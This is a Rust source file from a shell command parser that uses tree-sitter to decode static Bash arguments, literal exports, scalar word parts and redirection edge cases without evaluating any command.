use tree_sitter::{Language, Node, Parser, Tree};

use crate::{
    artifact::{
        AssignmentCommandFact, AssignmentOperator, AssignmentValueFact, CommandFact,
        CommandSubstitutionFact, CommandToken, CommandTokenKind, DeclarationCommandFact,
        DeclarationCommandKind, DiagnosticKind, FunctionDefinitionFact, ParseDiagnostic,
        ParseStatus, ParsedCommandArtifact, PipelinePosition, ProcessSubstitutionFact,
        ProcessSubstitutionOperator, RedirectionFact, RedirectionKind, RedirectionOperandFact,
        SourceSpan, StatementTerminator, UnsetCommandFact, VariableAssignmentFact,
    },
    error::ParseError,
};
use caushell_types::ShellKind;

mod heredoc_pipeline;
mod redirection_precedence;

/// Decode a shell token only when its value is a static argv string. This is
/// intentionally not an evaluator: expansions and pathname generation remain
/// unresolved, while backslash-quoted characters are decoded as shell data.
pub fn decode_static_shell_argument(text: &str, quoted: bool, node_kind: &str) -> Option<String> {
    if node_kind == "concatenation" {
        return with_single_argument(text, |node, source| decode_static_word_node(node, source));
    }
    if matches!(node_kind, "raw_string" | "ansi_c_string") {
        return Some(text.to_string());
    }
    if quoted && node_kind == "string" {
        let mut decoded = String::with_capacity(text.len());
        let mut chars = text.chars().peekable();
        while let Some(character) = chars.next() {
            match character {
                '$' if chars
                    .peek()
                    .is_some_and(|&next| crate::word_boundary::is_literal_dollar_follower(next)) =>
                {
                    decoded.push('$');
                }
                '$' | '`' => return None,
                '\\' => match chars.next()? {
                    escaped @ ('$' | '`' | '"' | '\\') => decoded.push(escaped),
                    '\n' => {}
                    other => {
                        decoded.push('\\');
                        decoded.push(other);
                    }
                },
                other => decoded.push(other),
            }
        }
        return Some(decoded);
    }

    let mut decoded = String::with_capacity(text.len());
    let mut chars = text.chars().peekable();
    while let Some(character) = chars.next() {
        match character {
            '\\' => match chars.next()? {
                '\n' => {}
                escaped => decoded.push(escaped),
            },
            '$' if node_kind == "word"
                && chars
                    .peek()
                    .is_some_and(|&next| crate::word_boundary::is_literal_dollar_follower(next)) =>
            {
                decoded.push('$');
            }
            '$' | '`' | '*' | '?' | '[' => return None,
            _ => decoded.push(character),
        }
    }
    Some(decoded)
}

// Rare concatenated quote proofs use the existing Bash grammar, not a second
// ad-hoc substitution parser. No commands or expansion values are evaluated.
// Ordinary words and whole quoted scalars retain their allocation-free proof.
fn with_single_argument<T>(
    text: &str,
    query: impl FnOnce(Node<'_>, &[u8]) -> Option<T>,
) -> Option<T> {
    if text.len() > 65536 {
        return None;
    }
    let text = shell_word_without_continuations(text);
    let source = format!("__argument__ {text}");
    let mut parser = Parser::new();
    parser
        .set_language(&language_for(ShellKind::Bash).ok()?)
        .ok()?;
    let tree = crate::word_boundary::parse(&mut parser, source.as_bytes()).ok()?;
    let root = tree.root_node();
    if root.has_error() || root.named_child_count() != 1 {
        return None;
    }
    let command = root.named_child(0)?;
    if command.kind() != "command" || command.named_child_count() != 2 {
        return None;
    }
    let word = command.named_child(1)?;
    if word.end_byte() != source.len() {
        return None;
    }
    query(word, source.as_bytes())
}

// A disposable grammar query has no source coordinates to remap. Normalize
// only lexical continuations here; command facts retain the original spelling
// and spans. Quoted literal/ANSI data is never rewritten as shell source.
fn shell_word_without_continuations(text: &str) -> std::borrow::Cow<'_, str> {
    if !text.contains("\\\n") {
        return std::borrow::Cow::Borrowed(text);
    }
    #[derive(Clone, Copy)]
    enum Quote {
        None,
        Single,
        Double,
        Ansi,
    }
    let mut quote = Quote::None;
    let mut chars = text.chars().peekable();
    let mut output = String::with_capacity(text.len());
    while let Some(ch) = chars.next() {
        match (quote, ch) {
            (Quote::Single, '\'') | (Quote::Ansi, '\'') => {
                quote = Quote::None;
                output.push(ch);
            }
            (Quote::Single, _) => output.push(ch),
            (Quote::Ansi, '\\') => {
                output.push(ch);
                if let Some(next) = chars.next() {
                    output.push(next);
                }
            }
            (Quote::Ansi, _) => output.push(ch),
            (_, '\\') => {
                if let Some(next) = chars.next() {
                    if next != '\n' {
                        output.push(ch);
                        output.push(next);
                    }
                } else {
                    output.push(ch);
                }
            }
            (Quote::None, '$') if chars.peek() == Some(&'\'') => {
                output.push('$');
                output.push(chars.next().unwrap());
                quote = Quote::Ansi;
            }
            (Quote::None, '\'') => {
                quote = Quote::Single;
                output.push(ch);
            }
            (Quote::None, '"') => {
                quote = Quote::Double;
                output.push(ch);
            }
            (Quote::Double, '"') => {
                quote = Quote::None;
                output.push(ch);
            }
            _ => output.push(ch),
        }
    }
    std::borrow::Cow::Owned(output)
}

fn decode_static_word_node(node: Node<'_>, source: &[u8]) -> Option<String> {
    match node.kind() {
        "word" | "number" => {
            let text = node.utf8_text(source).ok()?;
            if text.contains(['~', '\'', '"'])
                || text.contains(['{', '}']) && (text.contains(',') || text.contains(".."))
            {
                return None;
            }
            decode_static_shell_argument(text, false, node.kind())
        }
        "raw_string" => extract_token_text(node, source).map(|(text, _)| text),
        "ansi_c_string" => decode_exact_ansi_c_fragment(node.utf8_text(source).ok()?),
        "string" => {
            let text = extract_interpolated_string(node, source);
            decode_static_shell_argument(&text, true, "string")
        }
        "concatenation" => {
            let raw = node.utf8_text(source).ok()?;
            if unquoted_braces_may_expand(raw) {
                return None;
            }
            let mut result = String::new();
            let mut cursor = node.start_byte();
            for index in 0..node.named_child_count() {
                let child = node.named_child(index as u32)?;
                // Tree-sitter can represent special expansions such as $$ as
                // anonymous children. A named-child walk alone must not drop
                // those bytes and certify a different, shorter argv word.
                if child.start_byte() != cursor {
                    return None;
                }
                result.push_str(&decode_static_word_node(child, source)?);
                cursor = child.end_byte();
            }
            if cursor != node.end_byte() {
                // A terminal, unquoted '$' is literal Shell data. It may be
                // an anonymous grammar token too, but must be kept, not lost.
                // '$$', '$?', substitutions and all other gaps stay unknown.
                if source.get(cursor..node.end_byte()) != Some(b"$") {
                    return None;
                }
                result.push('$');
            }
            Some(result)
        }
        _ => None,
    }
}

/// Decode direct, foreground Bash export assignments with literal values.
pub fn parse_literal_exports(source: &str) -> Option<std::collections::BTreeMap<String, String>> {
    if source.contains(['\0', '\r']) {
        return None;
    }
    let mut parser = Parser::new();
    parser.set_language(&language_for(ShellKind::Bash).ok()?).ok()?;
    let source = source.as_bytes();
    let tree = crate::word_boundary::parse(&mut parser, source).ok()?;
    let root = tree.root_node();
    if root.has_error() {
        return None;
    }
    let mut exports = std::collections::BTreeMap::new();
    let mut cursor = root.walk();
    for declaration in root.children(&mut cursor) {
        if matches!(declaration.kind(), "comment" | ";" | "\n") {
            continue;
        }
        if declaration.kind() != "declaration_command"
            || declaration.child(0)?.kind() != "export"
            || declaration.child_count() == 1
        {
            return None;
        }
        let mut children = declaration.walk();
        for assignment in declaration.children(&mut children).skip(1) {
            let name = assignment.child(0)?;
            if assignment.kind() != "variable_assignment"
                || name.kind() != "variable_name"
                || assignment.child(1)?.kind() != "="
                || assignment.child_count() > 3
            {
                return None;
            }
            let value = match assignment.child(2) {
                Some(word) => decode_static_word_node(word, source)?,
                None => String::new(),
            };
            if value.contains('\0') {
                return None;
            }
            exports.insert(name.utf8_text(source).ok()?.to_owned(), value);
        }
    }
    Some(exports)
}

// Brace expansion precedes quote removal. Commas and dots inside quoted
// program text cannot turn surrounding literal braces into a shell vector.
// Keep real list/range syntax unresolved here; the Profile materializer owns
// its bounded Bash expansion and retains the selected shell kind.
fn unquoted_braces_may_expand(text: &str) -> bool {
    let mut quote = None;
    let mut groups = Vec::new();
    let mut chars = text.chars().peekable();
    while let Some(ch) = chars.next() {
        match (quote, ch) {
            (Some('\''), '\'') | (Some('"'), '"') => quote = None,
            (Some('\''), _) => {}
            (_, '\\') => {
                chars.next();
            }
            (Some('"'), _) => {}
            (None, '\'' | '"') => quote = Some(ch),
            (None, '{') => {
                if groups.len() >= 32 {
                    return true;
                }
                groups.push(false);
            }
            (None, ',' | '.') => {
                if ch == ',' || chars.peek() == Some(&'.') {
                    if let Some(group) = groups.last_mut() {
                        *group = true;
                    }
                }
            }
            (None, '}') => {
                if groups.pop() == Some(true) {
                    return true;
                }
            }
            _ => {}
        }
    }
    false
}

pub fn concatenated_argument_is_scalar(text: &str) -> bool {
    fn quoted_parameter(node: Node<'_>, source: &[u8], budget: &mut usize) -> bool {
        if *budget == 0 {
            return false;
        }
        *budget -= 1;
        let Ok(text) = node.utf8_text(source) else {
            return false;
        };
        let Some(body) = text.strip_prefix("${") else {
            return false;
        };
        // Only a scalar parameter head is a proof. Vector subscripts,
        // indirection and parameter transformations retain the fallback.
        let end = body
            .bytes()
            .take_while(|b| b.is_ascii_alphanumeric() || *b == b'_')
            .count();
        if end == 0 {
            return false;
        }
        let suffix = &body[end..];
        if !(suffix == "}"
            || [
                ":-", ":+", ":=", ":?", "-", "+", "=", "?", ":", "%", "#", "/", "^", ",",
            ]
            .iter()
            .any(|op| suffix.starts_with(op)))
        {
            return false;
        }
        fn expansions_are_scalar(node: Node<'_>, source: &[u8], budget: &mut usize) -> bool {
            if *budget == 0 {
                return false;
            }
            *budget -= 1;
            match node.kind() {
                "command_substitution" | "arithmetic_expansion" => true,
                "simple_expansion" => node.utf8_text(source).is_ok_and(|s| s != "$@"),
                "expansion" => quoted_parameter(node, source, budget),
                // In a double-quoted parameter operator word these quotes
                // are not an independent shell single-quote barrier. Do not
                // hide unparsed expansions behind tree-sitter's raw leaf.
                "raw_string" | "ansi_c_string" => node
                    .utf8_text(source)
                    .is_ok_and(|s| !s.contains(['$', '`'])),
                "word" => {
                    let Ok(word) = node.utf8_text(source) else {
                        return false;
                    };
                    // Parameter operator words may be opaque leaves containing
                    // $@. Query their quoted syntax, not their leaf-node count.
                    if !word.contains('$') {
                        return true;
                    }
                    with_single_argument(&format!("\"{word}\""), |word_node, word_source| {
                        Some(
                            word_node.kind() == "string"
                                && (0..word_node.named_child_count()).all(|i| {
                                    expansions_are_scalar(
                                        word_node.named_child(i as u32).unwrap(),
                                        word_source,
                                        budget,
                                    )
                                }),
                        )
                    })
                    .unwrap_or(false)
                }
                _ => (0..node.named_child_count()).all(|i| {
                    expansions_are_scalar(node.named_child(i as u32).unwrap(), source, budget)
                }),
            }
        }
        (0..node.named_child_count())
            .all(|i| expansions_are_scalar(node.named_child(i as u32).unwrap(), source, budget))
    }
    fn quoted_child(node: Node<'_>, source: &[u8]) -> bool {
        match node.kind() {
            // Inner shell words never become outer argv fields here.
            "command_substitution"
            | "arithmetic_expansion"
            | "string_content"
            | "escape_sequence" => true,
            "simple_expansion" => node.utf8_text(source).is_ok_and(|s| s != "$@"),
            "expansion" => quoted_parameter(node, source, &mut 256),
            _ => false,
        }
    }
    fn scalar(node: Node<'_>, source: &[u8]) -> bool {
        match node.kind() {
            "raw_string" | "ansi_c_string" => true,
            "word" | "number" => decode_static_word_node(node, source).is_some(),
            "string" => (0..node.named_child_count())
                .all(|i| quoted_child(node.named_child(i as u32).unwrap(), source)),
            "concatenation" => (0..node.named_child_count())
                .all(|i| scalar(node.named_child(i as u32).unwrap(), source)),
            _ => false,
        }
    }
    text.len() <= 8192
        && with_single_argument(text, |node, source| Some(scalar(node, source))).unwrap_or(false)
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ScalarArgumentPart {
    Literal(String),
    Parameter(String),
    CommandSubstitution(String),
    UnquotedParameter(String),
    UnquotedCommandSubstitution(String),
}

/// Decompose one scalar Bash word without evaluating its expansion values.
/// Dynamic parts must be double-quoted; static concatenated parts retain the
/// grammar's quote removal. Parameters are limited to plain scalar names.
pub fn scalar_argument_parts(
    text: &str,
    quoted: bool,
    node_kind: &str,
) -> Option<Vec<ScalarArgumentPart>> {
    scalar_word_parts(text, quoted, node_kind, false)
}

/// Decompose plain scalar expansions even when unquoted. The caller must
/// separately apply field splitting and account for pathname generation.
pub fn scalar_word_parts(
    text: &str,
    quoted: bool,
    node_kind: &str,
    allow_unquoted_expansions: bool,
) -> Option<Vec<ScalarArgumentPart>> {
    fn parameter(text: &str) -> bool {
        let name = text
            .strip_prefix("${")
            .and_then(|s| s.strip_suffix('}'))
            .or_else(|| text.strip_prefix('$'));
        name.is_some_and(|name| {
            let mut bytes = name.bytes();
            bytes
                .next()
                .is_some_and(|b| b.is_ascii_alphabetic() || b == b'_')
                && bytes.all(|b| b.is_ascii_alphanumeric() || b == b'_')
        })
    }
    fn parts(
        node: Node<'_>,
        source: &[u8],
        out: &mut Vec<ScalarArgumentPart>,
        budget: &mut usize,
        allow_unquoted_expansions: bool,
    ) -> Option<()> {
        *budget = budget.checked_sub(1)?;
        match node.kind() {
            "concatenation" => {
                if unquoted_braces_may_expand(node.utf8_text(source).ok()?) {
                    return None;
                }
                let mut cursor = node.start_byte();
                for i in 0..node.named_child_count() {
                    let child = node.named_child(i as u32)?;
                    if child.start_byte() != cursor {
                        return None;
                    }
                    parts(child, source, out, budget, allow_unquoted_expansions)?;
                    cursor = child.end_byte();
                }
                if cursor != node.end_byte() {
                    return None;
                }
            }
            "string" => {
                let mut literal_start = node.start_byte() + 1;
                let mut cursor = literal_start;
                let end = node.end_byte().checked_sub(1)?;
                let start_parts = out.len();
                for i in 0..node.named_child_count() {
                    *budget = budget.checked_sub(1)?;
                    let child = node.named_child(i as u32)?;
                    if child.start_byte() < cursor || child.end_byte() > end {
                        return None;
                    }
                    cursor = child.end_byte();
                    let text = child.utf8_text(source).ok()?;
                    let part = match child.kind() {
                        "string_content" | "escape_sequence" => continue,
                        "command_substitution" => {
                            ScalarArgumentPart::CommandSubstitution(text.into())
                        }
                        "simple_expansion" | "expansion" if parameter(text) => {
                            ScalarArgumentPart::Parameter(text.into())
                        }
                        _ => return None,
                    };
                    // Literal bytes may span anonymous and named nodes.
                    // Decode the whole run so a dollar retains its following
                    // punctuation, and stop at each real expansion.
                    let literal =
                        std::str::from_utf8(source.get(literal_start..child.start_byte())?).ok()?;
                    if !literal.is_empty() {
                        out.push(ScalarArgumentPart::Literal(decode_static_shell_argument(
                            literal, true, "string",
                        )?));
                    }
                    out.push(part);
                    literal_start = cursor;
                }
                let tail = std::str::from_utf8(source.get(literal_start..end)?).ok()?;
                if !tail.is_empty() || out.len() == start_parts {
                    out.push(ScalarArgumentPart::Literal(decode_static_shell_argument(
                        tail, true, "string",
                    )?));
                }
            }
            "simple_expansion" | "expansion"
                if allow_unquoted_expansions && parameter(node.utf8_text(source).ok()?) =>
            {
                out.push(ScalarArgumentPart::UnquotedParameter(
                    node.utf8_text(source).ok()?.into(),
                ));
            }
            "command_substitution" if allow_unquoted_expansions => {
                out.push(ScalarArgumentPart::UnquotedCommandSubstitution(
                    node.utf8_text(source).ok()?.into(),
                ))
            }
            _ => out.push(ScalarArgumentPart::Literal(decode_static_word_node(
                node, source,
            )?)),
        }
        Some(())
    }
    if text.len() > 65_536 {
        return None;
    }
    let source = if quoted && node_kind == "string" {
        format!("\"{text}\"")
    } else if matches!(node_kind, "concatenation" | "word")
        || allow_unquoted_expansions
            && matches!(
                node_kind,
                "simple_expansion" | "expansion" | "command_substitution"
            )
    {
        text.to_owned()
    } else {
        return None;
    };
    with_single_argument(&source, |node, source| {
        let mut out = Vec::new();
        parts(node, source, &mut out, &mut 256, allow_unquoted_expansions)?;
        Some(out)
    })
}

/// Exact shape of a foreground producer piped to a while loop with one
/// condition and one body command. Return the three command spans so callers
/// can attach evidence only to the guarded use in its original frame.
pub fn single_read_loop_pipeline(source: &str) -> Option<[SourceSpan; 3]> {
    if source.len() > 65536 {
        return None;
    }
    let mut parser = Parser::new();
    parser.set_language(&language_for(ShellKind::Bash).ok()?).ok()?;
    let tree = parse_with_descriptor_ownership(&mut parser, source, &[]).ok()?;
    let root = tree.tree.root_node();
    if root.has_error() || root.named_child_count() != 1 {
        return None;
    }
    let pipeline = root.named_child(0)?;
    if pipeline.kind() != "pipeline" || pipeline.child_count() != 3
        || pipeline.child(1)?.kind() != "|"
        || !source.get(..pipeline.start_byte())?.trim().is_empty()
        || !source.get(pipeline.end_byte()..)?.trim().is_empty()
    {
        return None;
    }
    let producer = pipeline.child(0)?;
    let loop_node = pipeline.child(2)?;
    if producer.kind() != "command" || loop_node.kind() != "while_statement"
        || loop_node.child(0)?.kind() != "while" || loop_node.named_child_count() != 2
    {
        return None;
    }
    let condition = loop_node.named_child(0)?;
    let body = loop_node.named_child(1)?;
    if condition.kind() != "command" || body.kind() != "do_group"
        || body.named_child_count() != 1 {
        return None;
    }
    let body_command = body.named_child(0)?;
    (body_command.kind() == "command").then(|| [
        span_for(producer), span_for(condition), span_for(body_command),
    ])
}

pub fn parse_command(
    raw_command: &str,
    shell_kind: ShellKind,
) -> Result<ParsedCommandArtifact, ParseError> {
    let language = language_for(shell_kind)?;

    let mut parser = Parser::new();
    parser
        .set_language(&language)
        .map_err(|error| ParseError::LanguageInit(error.to_string()))?;

    let tree = parse_with_descriptor_ownership(&mut parser, raw_command, &[])?;
    let source = raw_command.as_bytes();
    let root = tree.tree.root_node();
    let artifact = artifact_from_tree(
        raw_command,
        shell_kind,
        root,
        source,
        &tree.descriptors,
        &tree.here_strings,
        &tree.backticks,
        &tree.heredocs,
    );

    if artifact.status == ParseStatus::Partial {
        if shell_kind == ShellKind::Bash
            && let Some(repair) = compound_condition_separator_projection(root, source)
        {
            let repaired = parse_with_descriptor_ownership(&mut parser, &repair, &[])?;
            let candidate = artifact_from_tree(
                raw_command,
                shell_kind,
                repaired.tree.root_node(),
                source,
                &repaired.descriptors,
                &repaired.here_strings,
                &repaired.backticks,
                &repaired.heredocs,
            );
            if candidate.status == ParseStatus::Complete {
                return Ok(candidate);
            }
        }
        if let Some(repair) = read_write_redirection_repair(raw_command, &artifact.diagnostics) {
            let repaired_tree = parse_with_descriptor_ownership(&mut parser, repair.as_str(), &[])?;
            let repaired_artifact = artifact_from_tree(
                raw_command,
                shell_kind,
                repaired_tree.tree.root_node(),
                source,
                &repaired_tree.descriptors,
                &repaired_tree.here_strings,
                &repaired_tree.backticks,
                &repaired_tree.heredocs,
            );
            if repaired_artifact.status == ParseStatus::Complete {
                return Ok(repaired_artifact);
            }
        }

        if let Some(repair) = static_brace_command_repair(raw_command) {
            let repaired_tree = parse_with_descriptor_ownership(
                &mut parser,
                repair.source.as_str(),
                &repair.commands,
            )?;
            let repaired_source = repair.source.as_bytes();
            let mut repaired_artifact = artifact_from_tree(
                raw_command,
                shell_kind,
                repaired_tree.tree.root_node(),
                repaired_source,
                &repaired_tree.descriptors,
                &repaired_tree.here_strings,
                &repaired_tree.backticks,
                &repaired_tree.heredocs,
            );

            if repaired_artifact.status == ParseStatus::Complete
                && restore_static_brace_command_spans(
                    raw_command,
                    &repair.commands,
                    &mut repaired_artifact,
                )
            {
                return Ok(repaired_artifact);
            }
        }
    }

    Ok(artifact)
}

/// Bash can discard an unpaired final backslash when reading a script and
/// retain it as one literal byte when given a command string. Keep both
/// interpretations only when they differ in the final argument of a complete,
/// simple command. The caller must check both interpretations.
pub fn bash_terminal_argument_escape(
    source: &str,
) -> Option<[ParsedCommandArtifact; 2]> {
    let prefix = source.strip_suffix('\\')?;
    if prefix.ends_with('\\') || source.len() > 4096 {
        return None;
    }
    let mut discarded = parse_command(prefix, ShellKind::Bash).ok()?;
    let mut literal_source = source.to_owned();
    literal_source.push('\\');
    let mut retained = parse_command(&literal_source, ShellKind::Bash).ok()?;
    let [left] = discarded.commands.as_slice() else {
        return None;
    };
    let [right] = retained.commands.as_slice() else {
        return None;
    };
    if [&discarded, &retained].into_iter().any(|parsed| {
        parsed.status != ParseStatus::Complete || !parsed.redirections.is_empty()
    }) || [left, right].into_iter().any(|command| {
        command.in_pipeline
            || command.guarded
            || command.conditional_execution
            || command.control_flow_span.is_some()
            || command.shell_scope_span.is_some()
            || command.terminator.is_some()
            || command.span != command.top_level_span
            || !command.prefix_assignments.is_empty()
    }) {
        return None;
    }
    let right_arg = right.tokens.last()?;
    let separate = right.tokens.len() == left.tokens.len() + 1;
    if right_arg.kind != crate::CommandTokenKind::Arg
        || right_arg.quoted
        || right_arg.span.end_byte != source.len() + 1
    {
        return None;
    }
    let mut shape = retained.clone();
    shape.raw_command = discarded.raw_command.clone();
    let check = &mut shape.commands[0];
    check.text = left.text.clone();
    check.span = left.span.clone();
    check.top_level_span = left.top_level_span.clone();
    if separate {
        if right_arg.span.start_byte != prefix.len()
            || right_arg.text != r"\\"
            || !right_arg.command_substitutions.is_empty()
        {
            return None;
        }
        check.tokens.pop();
    } else {
        let left_arg = left.tokens.last()?;
        if left_arg.kind != crate::CommandTokenKind::Arg
            || left_arg.quoted
            || left_arg.span.start_byte != right_arg.span.start_byte
            || left_arg.span.end_byte != prefix.len()
            || left_arg.command_substitutions != right_arg.command_substitutions
        {
            return None;
        }
        *check.tokens.last_mut()? = left_arg.clone();
    }
    if shape != discarded {
        return None;
    }
    // Source positions continue to refer to the original request, including
    // the byte at EOF. Only the argument projection differs across branches.
    for (keeps_escape, parsed) in [(false, &mut discarded), (true, &mut retained)] {
        parsed.raw_command = source.to_owned();
        let command = &mut parsed.commands[0];
        command.text = source.get(command.span.start_byte..)?.to_owned();
        let cover_eof = |span: &mut crate::SourceSpan| {
            span.end_column = span.end_column + source.len() - span.end_byte;
            span.end_byte = source.len();
        };
        cover_eof(&mut command.span);
        cover_eof(&mut command.top_level_span);
        if keeps_escape || !separate {
            cover_eof(&mut command.tokens.last_mut()?.span);
        }
    }
    Some([discarded, retained])
}

struct DescriptorProjection {
    span: SourceSpan,
    operator_byte: usize,
}

struct DescriptorTree {
    tree: Tree,
    descriptors: Vec<DescriptorProjection>,
    here_strings: Vec<SourceSpan>,
    backticks: Vec<CommandSubstitutionFact>,
    heredocs: Vec<heredoc_pipeline::Projection>,
}

fn malformed_here_string_prefix(node: Node<'_>, bytes: &[u8]) -> Option<SourceSpan> {
    (node.kind() == "ERROR"
        && source_text(node, bytes) == "<<"
        && bytes.get(node.end_byte()) == Some(&b'<')
        && bytes.get(node.end_byte() + 1) != Some(&b'<')
        && node.parent().is_some_and(|parent| {
            matches!(parent.kind(), "file_redirect" | "redirected_statement")
        }))
    .then(|| {
        source_span_for_offsets(
            std::str::from_utf8(bytes).expect("shell source is UTF-8"),
            node.start_byte(),
            node.end_byte(),
        )
    })
}

fn is_signed_decimal_word(bytes: &[u8]) -> bool {
    matches!(bytes, [b'-' | b'+', digits @ ..] if !digits.is_empty()
        && digits.iter().all(u8::is_ascii_digit))
}

/// The grammar sometimes puts an IO number in argv (notably `0<&2`) or fails
/// on it (`000<file`, `0<<EOF`). Mask only AST-qualified, unquoted decimal IO
/// numbers while parsing, then restore their original descriptor facts. Spaces
/// preserve every byte/line coordinate; no surrogate source is ever executed.
fn parse_with_descriptor_ownership(
    parser: &mut Parser,
    source: &str,
    brace_expansions: &[StaticBraceCommand],
) -> Result<DescriptorTree, ParseError> {
    let projected = crate::backtick::project(parser, source)?;
    let bytes = source.as_bytes();
    let (mut tree, projected_source) =
        crate::syntax_compat::project(parser, projected.tree, bytes, projected.source)?;
    let mut projected_source = projected_source;
    let mut heredocs = Vec::new();
    if let Some((view, facts)) = heredoc_pipeline::project(tree.root_node(), bytes) {
        let merged = projected_source.get_or_insert_with(|| bytes.to_vec());
        for (index, byte) in view.into_iter().enumerate() {
            if byte != bytes[index] {
                merged[index] = byte;
            }
        }
        tree = crate::word_boundary::parse(parser, merged.as_slice())?;
        heredocs = facts;
    }
    if !bytes.iter().any(|byte| matches!(byte, b'<' | b'>')) {
        crate::command_boundary::restore_points(&mut tree, bytes, projected_source.as_deref());
        return Ok(DescriptorTree {
            tree,
            descriptors: Vec::new(),
            here_strings: Vec::new(),
            backticks: projected.facts,
            heredocs,
        });
    }
    let mut repaired_source = projected_source;
    let mut descriptors = Vec::new();
    let mut here_strings = Vec::new();
    walk(tree.root_node(), &mut |node| {
        // The scanner can swallow a lone stdin '-' between the tail of an
        // &&/|| list and its heredoc, without emitting an ERROR node. Qualify
        // only this exact AST sibling gap; a same-width word placeholder lets
        // extraction recover the original literal argv byte and its span.
        if node.kind() == "redirected_statement"
            && let Some(body) = node
                .child_by_field_name("body")
                .filter(|b| matches!(b.kind(), "list" | "command"))
        {
            for redirect in all_children(node)
                .into_iter()
                .filter(|n| n.kind() == "heredoc_redirect")
            {
                if let Some(gap) = bytes.get(body.end_byte()..redirect.start_byte()) {
                    let trimmed = gap.trim_ascii();
                    if trimmed == b"-" && !gap.contains(&b'\n') && !gap.contains(&b'\r') {
                        let offset = body.end_byte() + gap.iter().position(|b| *b == b'-').unwrap();
                        repaired_source.get_or_insert_with(|| bytes.to_vec())[offset] = b'x';
                    }
                }
            }
        }
        // Bash IO numbers are unsigned decimal words. The grammar can absorb
        // a signed argv word into a redirect descriptor (e.g. -200>out).
        // Project only this AST-qualified sign as a word character; extraction
        // still reads the original bytes and source coordinates.
        if node.kind() == "file_descriptor" {
            let text = &bytes[node.start_byte()..node.end_byte()];
            if is_signed_decimal_word(text) {
                repaired_source.get_or_insert_with(|| bytes.to_vec())[node.start_byte()] = b'x';
                return;
            }
        }
        // A close-FD operator followed by argv can hit the grammar's optional
        // destination branch and swallow/error on the first argument. Project
        // ONLY an AST-recognized close operator as duplication of FD 0. The
        // original adjacent '-' is restored as close semantics during fact
        // extraction; byte positions and the remaining argv stay unchanged.
        if node.kind() == "file_redirect" && node.has_error() {
            for child in all_children(node) {
                if !child.is_named() && matches!(source_text(child, bytes).as_str(), "<&-" | ">&-")
                {
                    repaired_source.get_or_insert_with(|| bytes.to_vec())[child.end_byte() - 1] =
                        b'0';
                }
            }
        }
        // The grammar can split a here-string following another redirect
        // into ERROR("<<") plus a file redirect("<"). Mask only this
        // AST-qualified operator prefix; restore the original carrier below.
        if let Some(prefix) = malformed_here_string_prefix(node, bytes) {
            repaired_source.get_or_insert_with(|| bytes.to_vec())
                [prefix.start_byte..prefix.end_byte]
                .fill(b' ');
            here_strings.push(prefix);
        }
        let numeric_word = node.kind() == "number" && !node.has_error()
            && node.parent().is_some_and(|parent| {
                matches!(parent.kind(), "command" | "command_name" | "declaration_command" | "unset_command" | "file_redirect")
                    // An existing redirect destination is not a new IO number.
                    && !(parent.kind() == "file_redirect"
                        && parent.child_by_field_name("destination") == Some(node)
                        && !(0..parent.child_count()).any(|index| child_at(parent, index).is_some_and(|child| {
                            !child.is_named() && matches!(source_text(child, bytes).as_str(), "<&-" | ">&-")
                        })))
            });
        let malformed_descriptor = matches!(
            node.kind(),
            "file_redirect" | "heredoc_redirect" | "herestring_redirect"
        ) && node.has_error();
        let misplaced_descriptor = node.kind() == "file_descriptor"
            && node.parent().is_some_and(|parent| parent.kind() == "ERROR");
        if !numeric_word && !malformed_descriptor && !misplaced_descriptor {
            return;
        }
        let start = node.start_byte();
        // Expansion-generated words are argv data, not new shell syntax:
        // `{cat,0}<input` passes "0" to cat; it does not redirect FD 0.
        if brace_expansions
            .iter()
            .any(|expansion| expansion.brace_start <= start && start < expansion.brace_end)
        {
            return;
        }
        let mut end = start;
        while bytes.get(end).is_some_and(u8::is_ascii_digit) {
            end += 1;
        }
        if end == start || (numeric_word && end != node.end_byte()) {
            return;
        }
        let mut next = end;
        // Bash removes unquoted line continuations before recognizing words.
        while bytes.get(next..next + 2) == Some(b"\\\n") {
            next += 2;
        }
        if !matches!(bytes.get(next), Some(b'<' | b'>')) {
            return;
        }
        let repaired = repaired_source.get_or_insert_with(|| bytes.to_vec());
        repaired[start..end].fill(b' ');
        // Descriptor metadata is captured before the final tree-coordinate
        // restoration, so derive its points from original source offsets.
        let span = source_span_for_offsets(source, start, end);
        descriptors.push(DescriptorProjection {
            span,
            operator_byte: next,
        });
    });
    let mut tree = match repaired_source.as_deref() {
        Some(repaired) => crate::word_boundary::parse(parser, repaired)?,
        None => tree,
    };
    // Removing an erroneous IO number can expose this second grammar error.
    // One bounded, error-only retry handles it without scanning raw strings
    // or looping until arbitrary malformed input happens to parse.
    if tree.root_node().has_error() {
        let mut retry = false;
        walk(tree.root_node(), &mut |node| {
            if let Some(prefix) = malformed_here_string_prefix(node, bytes)
                && !here_strings
                    .iter()
                    .any(|known| known.start_byte == prefix.start_byte)
            {
                repaired_source.get_or_insert_with(|| bytes.to_vec())
                    [prefix.start_byte..prefix.end_byte]
                    .fill(b' ');
                here_strings.push(prefix);
                retry = true;
            }
        });
        if retry {
            tree = crate::word_boundary::parse(
                parser,
                repaired_source.as_deref().expect("repair source exists"),
            )?;
        }
    }
    descriptors.sort_unstable_by_key(|descriptor| descriptor.operator_byte);
    descriptors.dedup_by_key(|descriptor| descriptor.operator_byte);
    crate::command_boundary::restore_points(&mut tree, bytes, repaired_source.as_deref());
    Ok(DescriptorTree {
        tree,
        descriptors,
        here_strings,
        backticks: projected.facts,
        heredocs,
    })
}

fn read_write_redirection_repair(
    raw_command: &str,
    diagnostics: &[ParseDiagnostic],
) -> Option<String> {
    let mut bytes = raw_command.as_bytes().to_vec();
    let mut repaired = false;
    for diagnostic in diagnostics {
        let index = diagnostic.span.start_byte;
        if diagnostic.kind != DiagnosticKind::ErrorNode {
            continue;
        }
        let greater_than =
            if diagnostic.text == ">" && index > 0 && bytes.get(index - 1..=index) == Some(b"<>") {
                Some(index)
            } else if diagnostic.text == "<" && bytes.get(index..index + 2) == Some(b"<>") {
                Some(index + 1)
            } else {
                None
            };
        if let Some(index) = greater_than {
            bytes[index] = b' ';
            repaired = true;
        }
    }
    repaired.then(|| String::from_utf8(bytes).expect("ASCII replacement preserves UTF-8"))
}

fn artifact_from_tree(
    raw_command: &str,
    shell_kind: ShellKind,
    root: Node<'_>,
    source: &[u8],
    descriptors: &[DescriptorProjection],
    here_strings: &[SourceSpan],
    backticks: &[CommandSubstitutionFact],
    heredocs: &[heredoc_pipeline::Projection],
) -> ParsedCommandArtifact {
    let (diagnostics, verified_grammar_gap) =
        collect_diagnostics_with_bash_coverage(root, source, shell_kind == ShellKind::Bash);
